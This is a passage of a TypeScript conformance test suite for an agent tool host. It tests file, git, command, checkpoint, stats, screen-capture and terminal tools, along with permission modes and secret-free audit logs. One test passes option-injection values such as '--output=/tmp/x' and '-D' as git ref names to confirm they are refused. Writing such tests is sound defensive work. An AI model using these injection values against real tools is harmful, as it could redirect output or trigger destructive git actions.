        const entries = target.host.audit?.() ?? [];
        expect(entries.map((entry) => [entry.tool, entry.decision, entry.outcome, entry.errorCode])).toEqual([
          ['fs.read', 'mode', 'ok', undefined],
          ['fs.write', 'deny', 'error', 'permission_denied'],
          ['cmd.run', 'allow_once', 'ok', undefined],
          ['fs.read', 'policy', 'error', 'outside_root'],
          ['cmd.run', 'policy', 'error', 'command_denied'],
        ]);
        const text = JSON.stringify(entries);
        expect(text).not.toContain('TOPSECRET');
        expect(text).not.toContain('abcdef1234567890');
        expect(text).not.toContain('abcdefghijklmnop');
        expect(entries[1]).toMatchObject({ target: 'secret.txt', mode: 'ask', category: 'edit' });
      });
    });

    describe('git', () => {
      it('status, diff, commit, log and branches', async () => {
        const target = await make({}, standardFixture({ git: true }));
        const clean = await ok(target, 'git.status', {});
        expect(clean).toMatchObject({ branch: 'main', clean: true, files: [] });
        expect(clean.head).toMatch(/^[0-9a-f]{40}$/);
        const read = await ok(target, 'fs.read', { path: 'src/a.ts' });
        await ok(target, 'fs.edit', {
          path: 'src/a.ts',
          baseEtag: read.etag,
          edits: [{ oldText: 'b = 2', newText: 'b = 5' }],
        });
        await ok(target, 'fs.write', { path: 'added.txt', content: 'new\n' });
        const dirty = await ok(target, 'git.status', {});
        expect([...dirty.files].sort((a, b) => (a.path < b.path ? -1 : 1))).toEqual([
          { path: 'added.txt', index: 'untracked', worktree: 'untracked' },
          { path: 'src/a.ts', index: 'unmodified', worktree: 'modified' },
        ]);
        const diff = await ok(target, 'git.diff', {});
        expect(diff.files.map((file) => [file.path, file.status])).toEqual(
          expect.arrayContaining([
            ['src/a.ts', 'modified'],
            ['added.txt', 'added'],
          ]),
        );
        expect(diff.files.find((file) => file.path === 'src/a.ts')?.hunks[0]?.lines).toEqual([
          ' export const a = 1;',
          '-export const b = 2;',
          '+export const b = 5;',
        ]);
        const commit = await ok(target, 'git.commit', { message: 'Change b\n\nAnd add a file.' });
        expect(commit.commit).toMatchObject({ subject: 'Change b', body: 'And add a file.' });
        expect(commit.branch).toBe('main');
        expect((await ok(target, 'git.status', {})).clean).toBe(true);
        const log = await ok(target, 'git.log', {});
        expect(log.commits.map((entry) => entry.subject)).toEqual(['Change b', 'Initial commit']);
        expect((await ok(target, 'git.log', { path: 'added.txt' })).commits).toHaveLength(1);
        await ok(target, 'git.branch.create', { name: 'feature/x', switch: true });
        const branches = await ok(target, 'git.branch.list', {});
        expect(branches.current).toBe('feature/x');
        expect(branches.branches.map((branch) => branch.name)).toEqual(['feature/x', 'main']);
        await ok(target, 'git.branch.switch', { name: 'main' });
        expect((await ok(target, 'git.status', {})).branch).toBe('main');
      });

      it('refuses ref names that could be options or are not valid', async () => {
        const target = await make({}, standardFixture({ git: true }));
        expect(await fails(target, 'git.branch.create', { name: '-D' })).toBe('invalid_input');
        expect(await fails(target, 'git.branch.create', { name: 'a..b' })).toBe('invalid_input');
        expect(await fails(target, 'git.branch.switch', { name: '--orphan' })).toBe('invalid_input');
        expect(await fails(target, 'git.log', { ref: '--output=/tmp/x' })).toBe('invalid_input');
        expect(await fails(target, 'git.diff', { base: '-p' })).toBe('invalid_input');
        expect(await fails(target, 'git.commit', { message: 'nothing' })).toBe('git_error');
      });

      it('asks before committing in ask mode', async () => {
        const asked: PermissionRequest[] = [];
        const target = await make(
          {
            mode: 'ask',
            ask: (request) => {
              asked.push(request);
              return Promise.resolve('deny');
            },
          },
          standardFixture({ git: true }),
        );
        expect(await fails(target, 'git.commit', { message: 'x', allowEmpty: true })).toBe('permission_denied');
        expect(asked.map((request) => [request.category, request.target])).toEqual([['vcs', 'x']]);
      });
    });

    describe('tests', () => {
      it('runs the tests with structured results, and a fix turns them green', async () => {
        const target = await make();
        const events: CallEvent[] = [];
        const failing = await call(target, 'test.run', {}, { onEvent: (event) => events.push(event) });
        if (!failing.ok) throw new Error(`${failing.error.code}: ${failing.error.message}`);
        expect(failing.output.status).toBe('failed');
        expect(failing.output.summary).toMatchObject({ total: 2, passed: 1, failed: 1, skipped: 0 });
        const failed = failing.output.suites
          .flatMap((suite) => suite.cases)
          .find((testCase) => testCase.status === 'failed');
        expect(failed?.name).toBe('adds');
        expect(failed?.failure?.message).toMatch(/strictly equal/);
        expect(failed?.failure?.location?.path).toBe('math.test.mjs');
        expect(failed?.failure?.location?.line).toBeGreaterThan(0);
        expect(events.filter((event) => event.kind === 'test.case')).toHaveLength(2);
        const read = await ok(target, 'fs.read', { path: 'math.mjs' });
        await ok(target, 'fs.write', { path: 'math.mjs', content: MATH_FIXED, baseEtag: read.etag });
        const passing = await ok(target, 'test.run', {});
        expect(passing.status).toBe('passed');
        expect(passing.summary).toMatchObject({ total: 2, passed: 2, failed: 0 });
      });
    });

    describe('checkpoints', () => {
      it('restores the files changed since, and deletes the ones created', async () => {
        const target = await make();
        const read = await ok(target, 'fs.read', { path: 'src/a.ts' });
        await ok(target, 'fs.edit', {
          path: 'src/a.ts',
          baseEtag: read.etag,
          edits: [{ oldText: 'a = 1', newText: 'a = 10' }],
        });
        const checkpoint = await ok(target, 'checkpoint.create', { label: 'before more', paths: ['created.txt'] });
        expect(checkpoint.files.map((file) => [file.path, file.existed])).toEqual([
          ['created.txt', false],
          ['src/a.ts', true],
        ]);
        const again = await ok(target, 'fs.read', { path: 'src/a.ts' });
        await ok(target, 'fs.edit', {
          path: 'src/a.ts',
          baseEtag: again.etag,
          edits: [{ oldText: 'b = 2', newText: 'b = 20' }],
        });
        await ok(target, 'fs.write', { path: 'created.txt', content: 'later\n' });
        const restored = await ok(target, 'checkpoint.restore', { checkpointId: checkpoint.checkpointId });
        expect(restored).toMatchObject({ restored: ['src/a.ts'], deleted: ['created.txt'] });
        expect((await ok(target, 'fs.read', { path: 'src/a.ts' })).content).toBe(
          'export const a = 10;\nexport const b = 2;\n',
        );
        expect(await fails(target, 'fs.read', { path: 'created.txt' })).toBe('not_found');
        expect((await ok(target, 'checkpoint.list', {})).checkpoints.map((entry) => entry.label)).toEqual([
          'before more',
        ]);
        expect(await fails(target, 'checkpoint.restore', { checkpointId: 'cp-unknown' })).toBe('not_found');
      });
    });

    describe('machine stats', () => {
      it('announces sys.stats and answers within the physical bounds', async () => {
        const target = await make();
        expect(target.host.hello.tools).toContain('sys.stats');
        const before = Date.now();
        const stats = await ok(target, 'sys.stats', {});
        expect(typeof stats.platform).toBe('string');
        expect(stats.cpu.cores).toBeGreaterThanOrEqual(1);
        if (stats.cpu.usagePercent !== null) {
          expect(stats.cpu.usagePercent).toBeGreaterThanOrEqual(0);
          expect(stats.cpu.usagePercent).toBeLessThanOrEqual(100);
        }
        for (const load of [stats.cpu.load1, stats.cpu.load5, stats.cpu.load15]) {
          if (load !== null) expect(load).toBeGreaterThanOrEqual(0);
        }
        expect(stats.memory.totalBytes).toBeGreaterThan(0);
        expect(stats.memory.availableBytes).toBeGreaterThan(0);
        expect(stats.memory.availableBytes).toBeLessThanOrEqual(stats.memory.totalBytes);
        if (stats.disk !== null) {
          expect(stats.disk.totalBytes).toBeGreaterThan(0);
          expect(stats.disk.freeBytes).toBeLessThanOrEqual(stats.disk.totalBytes);
        }
        expect(stats.uptimeSeconds).toBeGreaterThan(0);
        expect(stats.sampledAt).toBeGreaterThanOrEqual(before - 1_000);
      });

      it('is a read: it answers in plan mode, writes nothing and takes no input', async () => {
        const target = await make({ mode: 'plan' });
        await ok(target, 'sys.stats', {});
        expect(await fails(target, 'sys.stats', { path: 'x' })).toBe('invalid_input');
      });

      it('is cancellable', async () => {
        const target = await make();
        const controller = new AbortController();
        controller.abort();
        const result = await call(target, 'sys.stats', {}, { signal: controller.signal });
        // A host that answers instantly may finish before it looks at the signal: both are fine, a hang is not.
        if (!result.ok) expect(result.error.code).toBe('cancelled');
      });
    });

    // Protocol 1.2 (one bump, W2's A2 contract lane). The live cases hold for every host; each `it.skip` names the
    // lane whose handler turns it on, and that lane replaces the skip with the real case.
    describe('protocol 1.2', () => {
      it('announces 1.2 or later in major 1', async () => {
        const { host } = await make();
        expect(parseVersion(host.hello.protocol)?.minor).toBeGreaterThanOrEqual(2);
      });

      it('auto mode asks the controller for edits and commands, like ask, and reads freely', async () => {
        const asked: PermissionRequest[] = [];
        const target = await make({
          mode: 'auto',
          ask: (request) => {
            asked.push(request);
            return Promise.resolve('allow_once');
          },
        });
        expect(target.host.hello.permissionMode).toBe('auto');
        const read = await ok(target, 'fs.read', { path: 'README.md' });
        expect(read.content).toContain('Hello world.');
        expect(asked).toHaveLength(0);
        await ok(target, 'fs.write', { path: 'notes.txt', content: 'auto\n', baseEtag: null });
        await ok(target, 'cmd.run', { command: 'echo auto' });
        expect(asked.map((request) => request.category)).toEqual(['edit', 'execute']);
      });

      it('auto mode with nobody to ask refuses an edit', async () => {
        const target = await make({ mode: 'auto', ask: undefined });
        expect(await fails(target, 'fs.write', { path: 'notes.txt', content: 'x\n', baseEtag: null })).toBe(
          'permission_denied',
        );
      });

      it('answers unsupported for every 1.2 tool it does not announce', async () => {
        const target = await make({ mode: 'bypass', allowBypass: true });
        const inputs: Readonly<Record<(typeof TOOLS_ADDED_IN_1_2)[number], unknown>> = {
          'proc.spawn': { command: 'echo hi' },
          'proc.read': { procId: 'p1', offset: 0 },
          'proc.kill': { procId: 'p1', tree: true },
          'fs.readImage': { path: 'README.md' },
        };
        for (const tool of TOOLS_ADDED_IN_1_2) {
          if (target.host.hello.tools.includes(tool)) continue;
          expect(await fails(target, tool, inputs[tool])).toBe('unsupported');
        }
      });

      it.skip('proc.spawn starts a background process that outlives its call (handler: CC11, A2.12)', () => undefined);
      it.skip('proc.read reads output by offset, reports dropped bytes and the exit (handler: CC11, A2.12)', () =>
        undefined);
      it.skip('proc.kill with tree: true stops the process and its children (handler: CC11, A2.12)', () => undefined);
      it.skip('fs.readImage returns the media type, size and base64, scaled to maxEdge (handler: CC11, A2.15)', () =>
        undefined);
      (options.worker === true
        ? posixIt
        : (title: string, fn: () => Promise<void>) => {
            it.skip(title, fn);
          })('runs enveloped sessions over one worker connection with ack and resume', async () => {
        const target = await make();
        const worker = target.worker;
        if (worker === undefined) throw new Error('a worker factory must return `worker`');
        // A call running when the socket dies finishes on the worker while it is offline; its result is held
        // until acknowledged and arrives over the next socket after the worker's `resume`. It runs once.
        const late = call(target, 'cmd.run', { command: 'sleep 0.2; echo late >> once.txt; echo late' });
        await new Promise((resolve) => setTimeout(resolve, 50));
        worker.sever();
        await new Promise((resolve) => setTimeout(resolve, 600));
        worker.reattach();
        const result = await late;
        expect(result.ok).toBe(true);
        const after = await ok(target, 'fs.read', { path: 'once.txt' });
        expect(after.content).toBe('late\n');
      });
      it('reports enforcement per resource in hello and sys.stats, the same in both (A3.9)', async () => {
        const target = await make({ mode: 'bypass', allowBypass: true });
        const announced = target.host.hello.enforcement;
        // The Node host always probes; a host that does not (the in-memory one) says nothing in either place.
        if (target.host.hello.host.name === 'node-tool-host') expect(announced).toBeDefined();
        if (announced !== undefined) {
          expect(Object.keys(announced).sort()).toEqual([...ENFORCED_RESOURCES].sort());
          for (const resource of ENFORCED_RESOURCES) expect(['hard', 'weak', 'none']).toContain(announced[resource]);
        }
        if (!target.host.hello.tools.includes('sys.stats')) return;
        const stats = await ok(target, 'sys.stats', {});
        expect(stats.enforcement).toEqual(announced);
      });
    });

    // Protocol 1.3 (W3's one bump, the contract lane cc27): what every host does today, and a skipped case per handler
    // naming the lane whose handler turns it on (that lane replaces the skip with the real case).
    describe('protocol 1.3', () => {
      it('announces 1.3 or a later minor', async () => {
        const { host } = await make();
        // 1.4 added only the language-server tools (A5.4), so a 1.3 case holds on a 1.4 host.
        expect(host.hello.protocol).toMatch(/^1\.([3-9]|\d{2,})$/);
      });

      it('announces only 1.3 frames the protocol names, and its reports parse when present', async () => {
        const { host } = await make();
        for (const frame of host.hello.frames ?? []) expect(FRAMES_ADDED_IN_1_3).toContain(frame);
        if (host.hello.idle !== undefined) expect(parseIdleReport(host.hello.idle)).toEqual(host.hello.idle);
        if (host.hello.capabilities !== undefined) {
          expect(parseCapabilityReport(host.hello.capabilities)).toEqual(host.hello.capabilities);
        }
      });

      // The fake display is an X11 `xwd` stand-in, so the known-pixel and headless cases hold where the worker captures
      // through X11 (Linux). Elsewhere (Windows: PowerShell; macOS: screencapture) there is no display to fake or unset,
      // so the real screen is captured instead and the answer's shape is checked (T3 win-tool-host, 2026-11-17).
      it.skipIf(options.worker !== true || process.platform === 'linux')(
        'screen.capture on a non-X11 worker answers a real PNG, or refuses with its reason, never unannounced (A3.23)',
        async () => {
          const target = await make();
          const screen = target.worker?.screen;
          if (screen === undefined) throw new Error('a worker factory must return `worker.screen`');
          const shot = await screen({});
          if (!(target.worker?.frames ?? []).includes('screen.capture')) {
            expect(shot).toMatchObject({ ok: false, reason: 'unsupported' });
            return;
          }
          if (!shot.ok) {
            expect(SCREEN_REFUSALS).toContain(shot.reason);
            return;
          }
          expect(shot).toMatchObject({ mediaType: 'image/png', bytes: shot.data.byteLength });
          expect(shot.width).toBeGreaterThan(0);
          expect(shot.height).toBeGreaterThan(0);
          expect([...shot.data.subarray(0, 8)]).toEqual([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
        },
      );
      it.skipIf(options.worker !== true || process.platform !== 'linux')(
        'screen.capture answers screen.capture.result and the image as binary frames, or is never sent unannounced (A3.23)',
        async () => {
          const display = await fakeDisplay(xwdDump(48, 32, (x, y) => [x * 5, y * 7, 200]));
          const target = await make({ hostEnv: display.env });
          const screen = target.worker?.screen;
          if (screen === undefined) throw new Error('a worker factory must return `worker.screen`');
          const shot = await screen({});
          if (!(target.worker?.frames ?? []).includes('screen.capture')) {
            // A worker that does not announce the frame is never sent one: the hub answers for it.
            expect(shot).toMatchObject({ ok: false, reason: 'unsupported' });
            return;
          }
          if (!shot.ok) throw new Error(`${shot.reason}: ${shot.error}`);
          expect(shot).toMatchObject({ mediaType: 'image/png', width: 48, height: 32, bytes: shot.data.byteLength });
          expect(pngPixels(shot.data)?.at(9, 3)).toEqual([45, 21, 200]);
        },
      );
      it.skipIf(options.worker !== true || process.platform !== 'linux')(
        'screen.capture on a headless worker answers ok: false with its reason (A3.23)',
        async () => {
          const target = await make({ hostEnv: { DISPLAY: '', WAYLAND_DISPLAY: '' } });
          const shot = await target.worker?.screen?.({});
          expect(shot?.ok).toBe(false);
          if (shot?.ok === false) {
            expect(SCREEN_REFUSALS).toContain(shot.reason);
            if ((target.worker?.frames ?? []).includes('screen.capture')) expect(shot.reason).toBe('no_display');
          }
        },
      );
      it.skip('lane.clone makes a lane folder a clone of the bundle on its branch (end to end: server/features/machines/lanes-on-workers.test.ts, cc36 A3.13; the Rust worker announces no lane frames yet)', () =>
        undefined);
      it.skip('lane.push bundles base..branch from the lane folder and uploads it (end to end: server/features/machines/lanes-on-workers.test.ts, cc36 A3.13; the Rust worker announces no lane frames yet)', () =>
        undefined);
      it.skip('hello and sys.stats carry the same idle report (handler: cc37, A3.16)', () => undefined);
      it.skip('hello and sys.stats carry the same capability report (handler: cc37, A3.17)', () => undefined);
    });

    describe.skipIf(options.pty === false)('terminals', () => {
      it('opens a terminal, runs input in it and closes it', async () => {
        const target = await make({ mode: 'bypass', allowBypass: true });
        let output = '';
        const off = target.host.subscribe((event) => {
          if (event.kind === 'pty.output') output += event.data;
        });
        const opened = await ok(target, 'pty.open', { cols: 80, rows: 24 });
        await ok(target, 'pty.input', { ptyId: opened.ptyId, data: 'echo pty-says-hi\r' });
        await expect.poll(() => output, { timeout: 5_000 }).toContain('pty-says-hi');
        await ok(target, 'pty.resize', { ptyId: opened.ptyId, cols: 100, rows: 30 });
        await ok(target, 'pty.close', { ptyId: opened.ptyId });
        expect(await fails(target, 'pty.input', { ptyId: opened.ptyId, data: 'x' })).toBe('not_found');
        off();
      });
    });
  });
}

export { standardFixture, TEST_COMMAND, MATH_RULES } from './fixture.ts';
export type { ConformanceFixture, LinkTarget } from './fixture.ts';
